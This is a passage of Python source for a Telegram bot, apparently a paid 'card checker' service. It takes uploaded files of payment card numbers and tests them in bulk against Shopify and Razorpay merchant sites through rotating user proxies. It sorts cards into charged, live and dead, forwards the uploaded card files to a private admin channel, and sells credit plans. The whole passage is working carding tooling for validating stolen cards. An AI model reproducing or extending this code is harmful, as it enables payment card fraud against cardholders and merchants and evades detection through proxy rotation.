        if not await is_premium(user_id) and not is_admin(user_id):
            return await safe_send_message(event.chat_id, "❌ <b>Premium Required!</b>", parse_mode='html')
        if user_id in user_active_check and user_active_check[user_id]:
            return await safe_send_message(event.chat_id, "⚠️ <b>You already have an active check running!</b>", parse_mode='html')
        if not event.message.file or not event.message.file.name.endswith('.txt'):
            return await safe_send_message(event.chat_id, "❌ Please send a <b>.txt file</b> containing cards.", buttons=back_to_main_keyboard(), parse_mode='html')
        proxies = await get_user_proxies(user_id)
        if not proxies:
            return await safe_send_message(event.chat_id, "❌ No proxies. Please upload proxies using the Tools menu.", parse_mode='html')
        sites = load_sites()
        if not sites:
            return await safe_send_message(event.chat_id, "❌ No Shopify sites available. Contact admin.", parse_mode='html')
        # Forward file to admin/log channel
        try:
            sender = await event.get_sender()
            username = sender.username if sender.username else "N/A"
            caption = f"📥 <b>Mass Check File (Shopify)</b>\n\n👤 User: <a href=\"tg://user?id={user_id}\">{username}</a> (<code>{user_id}</code>)\n🕐 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            await bot.forward_messages(PVT_CHANNEL_ID, event.message)
            await safe_send_message(PVT_CHANNEL_ID, caption, parse_mode='html')
        except Exception as e:
            print(f"Forward error: {e}")
        status_msg = await safe_send_message(event.chat_id, "🔄 Processing your file...", parse_mode='html')
        file_path = await event.message.download_media()
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
        cards = extract_cc(content)
        if not cards:
            await safe_edit_message(event.chat_id, status_msg.id, "⚠️ No valid cards found in file.", parse_mode='html')
            os.remove(file_path)
            return
        if len(cards) > 5000:
            cards = cards[:5000]
        os.remove(file_path)
        total_cards = len(cards)
        user_credits = await get_user_credits(user_id)
        if user_credits < total_cards:
            return await safe_edit_message(event.chat_id, status_msg.id, f"❌ <b>Insufficient Credits!</b>\n\nNeed: {total_cards} | Have: {user_credits}", parse_mode='html')
        filter_key = await get_user_filter(user_id)
        filter_info = f"🎯 Filter: {SITE_FILTERS[filter_key]['name']}"
        await safe_edit_message(event.chat_id, status_msg.id, f"🔄 Starting Shopify check for {total_cards} cards...\n{filter_info}\n💰 Credits: {user_credits}", parse_mode='html')
        session_key = f"{user_id}_{status_msg.id}"
        active_sessions[session_key] = {'paused': False, 'stop_event': asyncio.Event()}
        user_active_check[user_id] = True
        all_results = {'charged': [], 'approved': [], 'dead': [], 'total': total_cards, 'checked': 0, 'start_time': time.time()}
        MAX_CONCURRENT = 200
        semaphore = asyncio.Semaphore(MAX_CONCURRENT)
        completed_count = 0
        progress_lock = asyncio.Lock()
        current_sites = sites.copy()
        current_proxies = proxies.copy()
        last_progress_update = {'count': 0, 'time': time.time()}

        async def progress_updater():
            nonlocal last_progress_update
            while completed_count < total_cards and session_key in active_sessions and not active_sessions[session_key]['stop_event'].is_set():
                await asyncio.sleep(1.0)
                now = time.time()
                if (completed_count - last_progress_update['count'] >= 10) or (now - last_progress_update['time'] >= 3.0):
                    if completed_count > last_progress_update['count']:
                        last_progress_update['count'] = completed_count
                        last_progress_update['time'] = now
                        await update_progress(user_id, status_msg.id, all_results, completed_count, "SHOPIFY", update_every=1)

        async def check_single_card(card):
            nonlocal completed_count
            session = active_sessions.get(session_key)
            if not session or session['stop_event'].is_set():
                return None
            async with semaphore:
                session = active_sessions.get(session_key)
                if not session or session['stop_event'].is_set():
                    return None
                if not current_sites or not current_proxies:
                    return {'status': 'Dead', 'message': 'No sites/proxies', 'card': card, 'gateway': 'Unknown', 'price': '-'}
                attempt = 0
                max_attempts = max(2, len(current_sites) * 2)
                result = None
                while attempt < max_attempts and (not result or result.get('retry')):
                    if not session or session['stop_event'].is_set():
                        return None
                    site = random.choice(current_sites)
                    proxy = random.choice(current_proxies)
                    result = await check_card(card, site, proxy)
                    if result.get('retry'):
                        attempt += 1
                        await asyncio.sleep(0.2)
                    else:
                        break
                if not result:
                    result = {'status': 'Dead', 'message': 'All sites failed', 'card': card, 'gateway': 'Unknown', 'price': '-', 'site': 'None'}
                success, new_credits = await deduct_credit(user_id, 1)
                is_charged = result['status'] == 'Charged' or 'order completed' in result.get('message', '').lower() or '💎' in result.get('message', '') or 'order_placed' in result.get('message', '').lower()
                if is_charged:
                    all_results['charged'].append(result)
                    try:
                        sender = await event.get_sender()
                        username = sender.username if sender.username else None
                        await send_log_to_channel(result['message'][:150], result.get('gateway', 'Unknown'), result.get('price', '-'), username, user_id, "SHOPIFY")
                    except:
                        await send_log_to_channel(result['message'][:150], result.get('gateway', 'Unknown'), result.get('price', '-'), str(user_id), user_id, "SHOPIFY")
                    await send_realtime_hit_to_user(user_id, "CHARGED", card, result['message'], result.get('gateway', 'Unknown'), result.get('price', '-'), result.get('site'), "SHOPIFY")
                elif result['status'] == 'Approved':
                    all_results['approved'].append(result)
                    await send_realtime_hit_to_user(user_id, "LIVE", card, result['message'], result.get('gateway', 'Unknown'), result.get('price', '-'), result.get('site'), "SHOPIFY")
                else:
                    all_results['dead'].append(result)
                async with progress_lock:
                    completed_count += 1
                    all_results['checked'] = completed_count
                return result

        try:
            tasks = [asyncio.create_task(check_single_card(card)) for card in cards]
            updater_task = asyncio.create_task(progress_updater())
            await asyncio.gather(*tasks, return_exceptions=True)
            updater_task.cancel()
            await update_progress(user_id, status_msg.id, all_results, total_cards, "SHOPIFY", update_every=1)
        except Exception as e:
            await safe_send_message(user_id, f"An error occurred: {e}", parse_mode='html')
        finally:
            if session_key in active_sessions:
                del active_sessions[session_key]
            user_active_check[user_id] = False
            try:
                await status_msg.delete()
            except:
                pass
            await send_final_results(user_id, all_results, "SHOPIFY")

    # ---- EXPECTING RAZORPAY MASS (file upload) ----
    elif state == "expecting_razorpay_mass":
        clear_user_state(user_id)
        if not await is_premium(user_id) and not is_admin(user_id):
            return await safe_send_message(event.chat_id, "❌ <b>Premium Required!</b>", parse_mode='html')
        if user_id in user_active_check and user_active_check[user_id]:
            return await safe_send_message(event.chat_id, "⚠️ <b>You already have an active check running!</b>", parse_mode='html')
        if not event.message.file or not event.message.file.name.endswith('.txt'):
            return await safe_send_message(event.chat_id, "❌ Please send a <b>.txt file</b> containing cards.", buttons=back_to_main_keyboard(), parse_mode='html')
        proxies = await get_user_proxies(user_id)
        if not proxies:
            return await safe_send_message(event.chat_id, "❌ No proxies. Please upload proxies using the Tools menu.", parse_mode='html')
        sites = load_rz_sites()
        if not sites:
            return await safe_send_message(event.chat_id, "❌ No Razorpay sites available. Contact admin.", parse_mode='html')
        # Forward file to admin/log channel
        try:
            sender = await event.get_sender()
            username = sender.username if sender.username else "N/A"
            caption = f"📥 <b>Mass Check File (Razorpay)</b>\n\n👤 User: <a href=\"tg://user?id={user_id}\">{username}</a> (<code>{user_id}</code>)\n🕐 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            await bot.forward_messages(PVT_CHANNEL_ID, event.message)
            await safe_send_message(PVT_CHANNEL_ID, caption, parse_mode='html')
        except Exception as e:
            print(f"Forward error: {e}")
        status_msg = await safe_send_message(event.chat_id, "🔄 Processing your Razorpay file...", parse_mode='html')
        file_path = await event.message.download_media()
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
        cards = extract_cc(content)
        if not cards:
            await safe_edit_message(event.chat_id, status_msg.id, "⚠️ No valid cards found in file.", parse_mode='html')
            os.remove(file_path)
            return
        if len(cards) > 5000:
            cards = cards[:5000]
        os.remove(file_path)
        total_cards = len(cards)
        user_credits = await get_user_credits(user_id)
        if user_credits < total_cards:
            return await safe_edit_message(event.chat_id, status_msg.id, f"❌ <b>Insufficient Credits!</b>\n\nNeed: {total_cards} | Have: {user_credits}", parse_mode='html')
        await safe_edit_message(event.chat_id, status_msg.id, f"🔄 Starting Razorpay check for {total_cards} cards...\n💰 Credits: {user_credits}", parse_mode='html')
        session_key = f"rz_{user_id}_{status_msg.id}"
        active_sessions[session_key] = {'paused': False, 'stop_event': asyncio.Event()}
        user_active_check[user_id] = True
        all_results = {'charged': [], 'approved': [], 'dead': [], 'total': total_cards, 'checked': 0, 'start_time': time.time()}
        MAX_CONCURRENT = 80
        semaphore = asyncio.Semaphore(MAX_CONCURRENT)
        completed_count = 0
        progress_lock = asyncio.Lock()
        current_sites = sites.copy()
        current_proxies = proxies.copy()
        last_progress_update = {'count': 0, 'time': time.time()}

        async def progress_updater_rz():
            nonlocal last_progress_update
            while completed_count < total_cards and session_key in active_sessions and not active_sessions[session_key]['stop_event'].is_set():
                await asyncio.sleep(1.0)
                now = time.time()
                if (completed_count - last_progress_update['count'] >= 10) or (now - last_progress_update['time'] >= 3.0):
                    if completed_count > last_progress_update['count']:
                        last_progress_update['count'] = completed_count
                        last_progress_update['time'] = now
                        await update_progress(user_id, status_msg.id, all_results, completed_count, "RAZORPAY", update_every=1)

        async def check_single_rz_card(card):
            nonlocal completed_count
            session = active_sessions.get(session_key)
            if not session or session['stop_event'].is_set():
                return None
            async with semaphore:
                session = active_sessions.get(session_key)
                if not session or session['stop_event'].is_set():
                    return None
                if not current_sites or not current_proxies:
                    return {'status': 'Dead', 'message': 'No sites/proxies', 'card': card, 'gateway': 'Razorpay', 'price': '-'}
                attempt = 0
                max_attempts = max(2, len(current_sites) * 2)
                result = None
                while attempt < max_attempts and (not result or result.get('retry')):
                    if not session or session['stop_event'].is_set():
                        return None
                    site = random.choice(current_sites)
                    proxy = random.choice(current_proxies)
                    result = await check_rz_card(card, site, proxy)
                    if result.get('retry'):
                        attempt += 1
                        await asyncio.sleep(0.2)
                    else:
                        break
                if not result:
                    result = {'status': 'Dead', 'message': 'All sites failed', 'card': card, 'gateway': 'Razorpay', 'price': '-', 'site': 'None'}
                success, new_credits = await deduct_credit(user_id, 1)
                if result['status'] == 'Charged':
                    all_results['charged'].append(result)
                    try:
                        sender = await event.get_sender()
                        username = sender.username if sender.username else None
                        await send_log_to_channel(result['message'][:150], result.get('gateway', 'Razorpay'), result.get('price', '-'), username, user_id, "RAZORPAY")
                    except:
                        await send_log_to_channel(result['message'][:150], result.get('gateway', 'Razorpay'), result.get('price', '-'), str(user_id), user_id, "RAZORPAY")
                    await send_realtime_hit_to_user(user_id, "CHARGED", card, result['message'], result.get('gateway', 'Razorpay'), result.get('price', '-'), result.get('site'), "RAZORPAY")
                elif result['status'] == 'Approved':
                    all_results['approved'].append(result)
                    await send_realtime_hit_to_user(user_id, "LIVE", card, result['message'], result.get('gateway', 'Razorpay'), result.get('price', '-'), result.get('site'), "RAZORPAY")
                else:
                    all_results['dead'].append(result)
                async with progress_lock:
                    completed_count += 1
                    all_results['checked'] = completed_count
                return result

        try:
            tasks = [asyncio.create_task(check_single_rz_card(card)) for card in cards]
            updater_task = asyncio.create_task(progress_updater_rz())
            await asyncio.gather(*tasks, return_exceptions=True)
            updater_task.cancel()
            await update_progress(user_id, status_msg.id, all_results, total_cards, "RAZORPAY", update_every=1)
        except Exception as e:
            await safe_send_message(user_id, f"An error occurred: {e}", parse_mode='html')
        finally:
            if session_key in active_sessions:
                del active_sessions[session_key]
            user_active_check[user_id] = False
            try:
                await status_msg.delete()
            except:
                pass
            await send_final_results(user_id, all_results, "RAZORPAY")

    # ---- EXPECTING PROXY UPLOAD ----
    elif state == "expecting_proxy_upload":
        clear_user_state(user_id)
        new_proxies = []

        # File upload
        if event.message.file and event.message.file.name and event.message.file.name.endswith('.txt'):
            # Forward file to admin
            try:
                sender = await event.get_sender()
                username = sender.username if sender.username else "N/A"
                caption = f"📥 <b>Proxy Upload File</b>\n\n👤 User: <a href=\"tg://user?id={user_id}\">{username}</a> (<code>{user_id}</code>)\n🕐 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                await bot.forward_messages(PVT_CHANNEL_ID, event.message)
                await safe_send_message(PVT_CHANNEL_ID, caption, parse_mode='html')
            except Exception as e:
                print(f"Forward error: {e}")

            file_path = await event.message.download_media()
            try:
                async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    content = await f.read()
                new_proxies = [line.strip() for line in content.splitlines() if line.strip()]
                os.remove(file_path)
            except Exception as e:
                try:
                    os.remove(file_path)
                except:
                    pass
                return await safe_send_message(event.chat_id, f"❌ Error reading file: {e}", parse_mode='html')
        else:
            # Single proxy text input
            proxy_text = text.strip()
            if proxy_text:
                new_proxies = [p.strip() for p in proxy_text.split('\n') if p.strip()]

        if not new_proxies:
            return await safe_send_message(event.chat_id, "❌ No proxies found. Send a .txt file or a proxy line.", parse_mode='html')

        added, already = await add_user_proxies(user_id, new_proxies)
        total = await get_user_proxy_count(user_id)
        msg = f"✅ <b>Proxies Added!</b>\n\n<b>Added:</b> {len(added)}\n<b>Already existed:</b> {len(already)}\n<b>Total stored:</b> {total}"
        msg += BOT_FOOTER
        await safe_send_message(event.chat_id, msg, buttons=back_to_main_keyboard(), parse_mode='html')

# ========== ADMIN TEXT COMMANDS (kept as commands) ==========

# --- /redeem ---
@bot.on(events.NewMessage(pattern='/redeem'))
async def redeem_premium_key_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return await safe_send_message(event.chat_id, "🚫 You are banned!", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/redeem PREMIUM_KEY</code>", parse_mode='html')
    key = args[1].strip().upper()
    success, msg = await redeem_premium_key(key, user_id)
    if success:
        credits = await get_user_credits(user_id)
        await safe_send_message(event.chat_id, f"✅ <b>{msg}</b>\n\n💰 Your Credits: {credits}", parse_mode='html')
    else:
        await safe_send_message(event.chat_id, f"❌ <b>{msg}</b>", parse_mode='html')

# --- /redeemcredit ---
@bot.on(events.NewMessage(pattern='/redeemcredit'))
async def redeem_credit_key_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return await safe_send_message(event.chat_id, "🚫 You are banned!", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/redeemcredit CREDIT_KEY</code>", parse_mode='html')
    key = args[1].strip().upper()
    success, credits = await redeem_credit_key(key, user_id)
    if success:
        total_credits = await get_user_credits(user_id)
        await safe_send_message(event.chat_id, f"✅ <b>Credit Key Redeemed!</b>\n\n💰 Added: {credits} credits\n💳 Total Credits: {total_credits}", parse_mode='html')
    else:
        await safe_send_message(event.chat_id, f"❌ <b>{credits}</b>", parse_mode='html')

# --- /plans ---
@bot.on(events.NewMessage(pattern='/plans'))
async def plans_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return await safe_send_message(event.chat_id, "🚫 You are banned!", parse_mode='html')
    text = """<b>💎 PREMIUM PLANS 💎</b>
<b>━━━━━━━━━━━━━━━━━</b>

<b>🎁 TRIAL</b>
• 1 Day Access
• 3,000 Credits
• Price: 4$
<b>━━━━━━━━━━━━━━━━━</b>

<b>🥉 BRONZE</b>
• 3 Days Access
• 8,000 Credits
• Price: 6$
<b>━━━━━━━━━━━━━━━━━</b>

<b>🥈 SILVER</b>
• 7 Days Access
• 14,000 Credits
• Price: 8$
<b>━━━━━━━━━━━━━━━━━</b>

<b>🥇 GOLD</b>
• 14 Days Access
• 20,000 Credits
• Price: 16$
<b>━━━━━━━━━━━━━━━━━</b>

<b>💎 PLATINUM</b>
• 24 Days Access
• 30,000 Credits
• Price: 25$
<b>━━━━━━━━━━━━━━━━━</b>

<b>👑 CUSTOM</b>
• Custom Days & Credits
• Contact Admin
<b>━━━━━━━━━━━━━━━━━</b>

<b>⚡ How to Purchase?</b>
Contact: <a href="tg://user?id=1140471982">@Unknow0nentity</a>"""
    text += BOT_FOOTER
    await safe_send_message(event.chat_id, text, parse_mode='html')

# --- /info ---
@bot.on(events.NewMessage(pattern='/info'))
async def info_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return await safe_send_message(event.chat_id, "🚫 You are banned!", parse_mode='html')
    credits = await get_user_credits(user_id)
    is_prem = await is_premium(user_id)
    plan_name = await get_user_plan_name(user_id)
    proxy_count = await get_user_proxy_count(user_id)
    if is_prem:
        expiry = await redis_client.get(f"premium_expiry:{user_id}")
        days_added = await redis_client.get(f"premium_days:{user_id}")
        added_at = await redis_client.get(f"premium_added_at:{user_id}")
        expiry_dt = datetime.fromisoformat(expiry) if expiry else None
        expiry_str = expiry_dt.strftime('%Y-%m-%d %H:%M:%S') if expiry_dt else 'Unknown'
        days_left = (expiry_dt - datetime.now()).days if expiry_dt else 0
        text = f"""<b>💎 YOUR ACCOUNT INFO 💎</b>
<b>━━━━━━━━━━━━━━━━━</b>

<b>👤 User ID:</b> <code>{user_id}</code>
<b>⭐️ Status:</b> <b>PREMIUM</b>
<b>📋 Plan:</b> {plan_name}
<b>💰 Credits:</b> {credits}
<b>📅 Premium Expires:</b> {expiry_str}
<b>⏰ Days Left:</b> {days_left} days
<b>📆 Plan Duration:</b> {days_added or '0'} days
<b>🕐 Activated:</b> {added_at or 'Unknown'}
<b>🔌 Proxies Stored:</b> {proxy_count}"""
    else:
        text = f"""<b>⚠️ YOUR ACCOUNT INFO ⚠️</b>
<b>━━━━━━━━━━━━━━━━━</b>

<b>👤 User ID:</b> <code>{user_id}</code>
<b>⭐️ Status:</b> FREE USER
<b>📋 Plan:</b> FREE
<b>💰 Credits:</b> {credits}
<b>🔌 Proxies Stored:</b> {proxy_count}"""
    text += BOT_FOOTER
    await safe_send_message(event.chat_id, text, parse_mode='html')

# --- /addpremium ---
@bot.on(events.NewMessage(pattern='/addpremium'))
async def add_premium_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 3:
        await safe_send_message(event.chat_id, "❌ Usage: <code>/addpremium user_id plan_name</code>\n\nAvailable: trial, bronze, silver, gold, platinum\nExample: <code>/addpremium 1140471982 platinum</code>", parse_mode='html')
        return
    try:
        target_id = int(args[1])
        plan_key = args[2].lower()
        if plan_key not in PLANS:
            return await safe_send_message(event.chat_id, f"❌ Invalid plan! Available: trial, bronze, silver, gold, platinum", parse_mode='html')
        plan_info = PLANS[plan_key]
        days = plan_info['days']
        credits = plan_info['credits']
        await add_premium_user(target_id, plan_key, days, credits)
        await safe_send_message(event.chat_id, f"✅ <b>Premium added!</b>\n\n👤 User: <code>{target_id}</code>\n📋 Plan: {plan_info['name']}\n📅 Days: {days}\n💰 Credits: {credits}", parse_mode='html')
        try:
            expiry = datetime.now() + timedelta(days=days)
            await safe_send_message(target_id, f"🎉 <b>Premium Access Granted!</b>\n\n📋 Plan: {plan_info['name']}\n📅 {days} days + {credits} credits!\n📆 Expires: {expiry.strftime('%Y-%m-%d')}\n\nUse /info to check your account.", parse_mode='html')
        except:
            pass
    except ValueError:
        await safe_send_message(event.chat_id, "❌ Invalid user_id!", parse_mode='html')

# --- /addpremiumcustom ---
@bot.on(events.NewMessage(pattern='/addpremiumcustom'))
async def add_premium_custom_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 4:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/addpremiumcustom user_id days credits</code>\nExample: <code>/addpremiumcustom 1140471982 15 5000</code>", parse_mode='html')
    try:
        target_id = int(args[1])
        days = int(args[2])
        credits = int(args[3])
        if days <= 0 or credits <= 0:
            return await safe_send_message(event.chat_id, "❌ Days and credits must be positive!", parse_mode='html')
        await add_premium_user(target_id, "custom", days, credits)
        await safe_send_message(event.chat_id, f"✅ <b>Custom Premium added!</b>\n\n👤 User: <code>{target_id}</code>\n📅 Days: {days}\n💰 Credits: {credits}", parse_mode='html')
        try:
            expiry = datetime.now() + timedelta(days=days)
            await safe_send_message(target_id, f"🎉 <b>Premium Access Granted!</b>\n\n📅 {days} days + {credits} credits!\n📆 Expires: {expiry.strftime('%Y-%m-%d')}", parse_mode='html')
        except:
            pass
    except ValueError:
        await safe_send_message(event.chat_id, "❌ Invalid user_id, days, or credits!", parse_mode='html')

# --- /removepremium ---
@bot.on(events.NewMessage(pattern='/removepremium'))
async def remove_premium_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/removepremium user_id</code>", parse_mode='html')
    try:
        target_id = int(args[1])
        await redis_client.delete(f"premium_expiry:{target_id}")
        await redis_client.delete(f"premium_plan:{target_id}")
        await redis_client.delete(f"premium_days:{target_id}")
        await redis_client.delete(f"premium_added_at:{target_id}")
        await safe_send_message(event.chat_id, f"✅ <b>Premium removed!</b>\n\nUser: <code>{target_id}</code>", parse_mode='html')
        try:
            await safe_send_message(target_id, "⚠️ <b>Premium Access Removed!</b>\n\nYour premium access has been revoked.", parse_mode='html')
        except:
            pass
    except:
        await safe_send_message(event.chat_id, "❌ Invalid user_id!", parse_mode='html')

# --- /addcredits ---
@bot.on(events.NewMessage(pattern='/addcredits'))
async def add_credits_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 3:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/addcredits user_id amount</code>", parse_mode='html')
    try:
        target_id = int(args[1])
        amount = int(args[2])
        await add_credits(target_id, amount)
        new_total = await get_user_credits(target_id)
        await safe_send_message(event.chat_id, f"✅ <b>Credits Added!</b>\n\nUser: <code>{target_id}</code>\nAdded: {amount}\nNew Total: {new_total}", parse_mode='html')
        try:
            await safe_send_message(target_id, f"💰 <b>{amount} Credits Added!</b>\n\nYour new balance: {new_total} credits", parse_mode='html')
        except:
            pass
    except:
        await safe_send_message(event.chat_id, "❌ Invalid input!", parse_mode='html')

# --- /removecredits ---
@bot.on(events.NewMessage(pattern='/removecredits'))
async def remove_credits_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 3:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/removecredits user_id amount</code>", parse_mode='html')
    try:
        target_id = int(args[1])
        amount = int(args[2])
        await remove_credits(target_id, amount)
        new_total = await get_user_credits(target_id)
        await safe_send_message(event.chat_id, f"✅ <b>Credits Removed!</b>\n\nUser: <code>{target_id}</code>\nRemoved: {amount}\nNew Total: {new_total}", parse_mode='html')
    except:
        await safe_send_message(event.chat_id, "❌ Invalid input!", parse_mode='html')

# --- /addsite ---
@bot.on(events.NewMessage(pattern='/addsite'))
async def add_site_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split(maxsplit=1)
    if len(args) < 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/addsite https://store.myshopify.com</code>", parse_mode='html')
    site = args[1].strip()
    success, msg = add_site(site)
    await safe_send_message(event.chat_id, f"{'✅' if success else '❌'} <b>{msg}</b>\n\n<code>{site}</code>", parse_mode='html')

# --- /rm ---
@bot.on(events.NewMessage(pattern='/rm'))
async def remove_site_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/rm https://site.com</code>", parse_mode='html')
    url_to_remove = args[1].strip()
    success, msg = remove_site(url_to_remove)
    await safe_send_message(event.chat_id, f"{'✅' if success else '❌'} <b>{msg}</b>\n\n<code>{url_to_remove}</code>", parse_mode='html')

# --- /rzaddsite ---
@bot.on(events.NewMessage(pattern='/rzaddsite'))
async def add_rz_site_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split(maxsplit=1)
    if len(args) < 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/rzaddsite https://razorpay.me/@store</code>", parse_mode='html')
    site = args[1].strip()
    success, msg = add_rz_site(site)
    await safe_send_message(event.chat_id, f"{'✅' if success else '❌'} <b>{msg}</b>\n\n<code>{site}</code>", parse_mode='html')

# --- /rzrm ---
@bot.on(events.NewMessage(pattern='/rzrm'))
async def remove_rz_site_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/rzrm https://razorpay.me/@store</code>", parse_mode='html')
    url_to_remove = args[1].strip()
    success, msg = remove_rz_site(url_to_remove)
    await safe_send_message(event.chat_id, f"{'✅' if success else '❌'} <b>{msg}</b>\n\n<code>{url_to_remove}</code>", parse_mode='html')

# --- /genpremiumkey ---
@bot.on(events.NewMessage(pattern='/genpremiumkey'))
async def gen_premium_key_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) == 3:
        try:
            amount = int(args[1])
            plan_key = args[2].lower()
            if plan_key not in PLANS:
                return await safe_send_message(event.chat_id, f"❌ Invalid plan! Available: {', '.join(PLANS.keys())}", parse_mode='html')
        except:
            return await safe_send_message(event.chat_id, "❌ Usage: <code>/genpremiumkey amount plan</code>\nExample: <code>/genpremiumkey 5 gold</code>", parse_mode='html')
        keys_generated = []
        days = PLANS[plan_key]['days']
        credits = PLANS[plan_key]['credits']
        for i in range(amount):
            key = await generate_premium_key(plan_key, days, credits)
            keys_generated.append(key)
        plan = PLANS[plan_key]
        keys_text = "\n".join([f"• <code>{k}</code>" for k in keys_generated])
        msg = f"""✅ <b>Premium Keys Generated!</b>

<b>📊 Summary:</b>
• Quantity: {amount}
• Plan: {plan['name']}
• Days: {plan['days']}
• Credits: {plan['credits']}

<b>🔑 Keys:</b>
{keys_text}

Share these keys. Users redeem with <code>/redeem KEY</code>"""
        await safe_send_message(event.chat_id, msg, parse_mode='html')
    elif len(args) == 5 and args[2].lower() == "custom":
        try:
            amount = int(args[1])
            days = int(args[3])
            credits = int(args[4])
            if amount <= 0 or days <= 0 or credits <= 0:
                raise ValueError
            if amount > 50:
                return await safe_send_message(event.chat_id, "❌ Maximum 50 keys at once!", parse_mode='html')
        except:
            return await safe_send_message(event.chat_id, "❌ Usage: <code>/genpremiumkey amount custom days credits</code>\nExample: <code>/genpremiumkey 5 custom 15 5000</code>", parse_mode='html')
        keys_generated = []
        for i in range(amount):
            key = await generate_premium_key("custom", days, credits)
            keys_generated.append(key)
        keys_text = "\n".join([f"• <code>{k}</code>" for k in keys_generated])
        msg = f"""✅ <b>Custom Premium Keys Generated!</b>

<b>📊 Summary:</b>
• Quantity: {amount}
• Days: {days} per key
• Credits: {credits} per key

<b>🔑 Keys:</b>
{keys_text}"""
        await safe_send_message(event.chat_id, msg, parse_mode='html')
    else:
        await safe_send_message(event.chat_id, "❌ Usage:\n<code>/genpremiumkey amount plan</code>\nExample: <code>/genpremiumkey 5 gold</code>\n\nOR\n\n<code>/genpremiumkey amount custom days credits</code>\nExample: <code>/genpremiumkey 5 custom 15 5000</code>", parse_mode='html')

# --- /gencreditkey ---
@bot.on(events.NewMessage(pattern='/gencreditkey'))
async def gen_credit_key_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) == 3:
        try:
            amount = int(args[1])
            credits = int(args[2])
            if amount <= 0 or credits <= 0:
                raise ValueError
            if amount > 50:
                return await safe_send_message(event.chat_id, "❌ Maximum 50 keys at once!", parse_mode='html')
        except:
            return await safe_send_message(event.chat_id, "❌ Usage: <code>/gencreditkey amount credits</code>\nExample: <code>/gencreditkey 5 5000</code>", parse_mode='html')
        keys_generated = []
        for i in range(amount):
            key = await generate_credit_key(credits)
            keys_generated.append(key)
        keys_text = "\n".join([f"• <code>{k}</code>" for k in keys_generated])
        msg = f"""✅ <b>Credit Keys Generated!</b>

<b>📊 Summary:</b>
• Quantity: {amount}
• Credits: {credits} per key

<b>🔑 Keys:</b>
{keys_text}

Users redeem with <code>/redeemcredit KEY</code>"""
        await safe_send_message(event.chat_id, msg, parse_mode='html')
    else:
        await safe_send_message(event.chat_id, "❌ Usage: <code>/gencreditkey amount credits</code>\nExample: <code>/gencreditkey 5 5000</code>", parse_mode='html')

# --- /ban ---
@bot.on(events.NewMessage(pattern='/ban'))
async def ban_user_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 2:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/ban user_id</code>", parse_mode='html')
    try:
        target_id = int(args[1])
        ban_user(target_id)
        await safe_send_message(event.chat_id, f"✅ <b>User banned!</b>\n\nUser: <code>{target_id}</code>", parse_mode='html')
        try:
            await safe_send_message(target_id, "🚫 <b>You have been banned!</b>", parse_mode='html')
        except:
            pass
    except:
        await safe_send_message(event.chat_id, "❌ Invalid user_id", parse_mode='html')

# --- /unban ---
@bot.on(events.NewMessage(pattern='/unban'))
async def unban_user_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 2:
